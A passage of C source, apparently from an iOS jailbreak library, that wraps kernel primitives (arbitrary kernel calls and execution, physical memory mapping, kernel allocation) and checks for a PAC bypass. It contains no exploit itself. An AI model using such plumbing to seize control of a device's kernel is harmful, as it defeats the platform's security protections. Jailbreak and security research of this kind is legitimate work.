{
	if (gPrimitives.physaccess_mapped) {
		uint64_t pa = kvtophys(va);
		if (pa == 0) return -1;
		return gPrimitives.physaccess_mapped(pa, size, accessorBlock);
	}
	return -1;
}

int kcall(uint64_t *result, uint64_t func, int argc, const uint64_t *argv)
{
	if (gPrimitives.kcall) {
		uint64_t resultTmp = gPrimitives.kcall(func, argc, argv);
		if(result) *result = resultTmp;
		return 0;
	}
	return -1;
}

int kexec(kRegisterState *state)
{
	if (gPrimitives.kexec) {
		gPrimitives.kexec(state);
		return 0;
	}
	return -1;
}

int kmap(uint64_t pa, uint64_t size, void **uaddr)
{
	if (gPrimitives.kmap) {
		return gPrimitives.kmap(pa, size, uaddr);
	}
	return -1;
}

int kalloc_with_options(uint64_t *addr, uint64_t size, kalloc_options options)
{
	if (options == KALLOC_OPTION_GLOBAL && gPrimitives.kalloc_global) {
		return gPrimitives.kalloc_global(addr, size);
	}
	else if (options == KALLOC_OPTION_LOCAL && gPrimitives.kalloc_local) {
		return gPrimitives.kalloc_local(addr, size);
	}
	return -1;
}

int kalloc(uint64_t *addr, uint64_t size)
{
	return kalloc_with_options(addr, size, KALLOC_OPTION_GLOBAL);
}

int kfree(uint64_t addr, uint64_t size)
{
	if (gPrimitives.kfree_global) {
		return gPrimitives.kfree_global(addr, size);
	}
	return -1;
}

bool is_kcall_available(void)
{
	if (host_is_arm64e()) {
		return jbinfo(usesPACBypass);
	}
	else {
		if (__builtin_available(iOS 16.0, *)) {
			return false;
		}
		return true;
	}
}
